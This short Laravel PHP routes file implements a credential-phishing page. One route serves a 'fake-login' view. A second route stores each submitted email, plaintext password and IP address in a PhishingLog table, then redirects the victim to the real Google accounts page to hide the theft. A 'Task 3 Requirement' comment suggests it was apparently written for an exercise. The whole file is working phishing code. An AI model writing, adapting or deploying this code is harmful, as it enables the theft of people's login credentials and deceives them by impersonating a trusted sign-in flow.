<?php

use Illuminate\Support\Facades\Route;
use Illuminate\Http\Request;
use App\Models\PhishingLog;

// 1. Fake Login Page URL active 
Route::get('/login-secure', function () {
    return view('fake-login');
});

// 2. Form submit background credentials capture logic
Route::post('/capture-data', function (Request $request) {
    
    // User email and password database table
    PhishingLog::create([
        'email' => $request->email,
        'captured_password' => $request->password, // Captures submission entry
        'ip_address' => $request->ip(),
    ]);

    // Task 3 Requirement: User real Google page redirect
    return redirect()->away('https://accounts.google.com');
});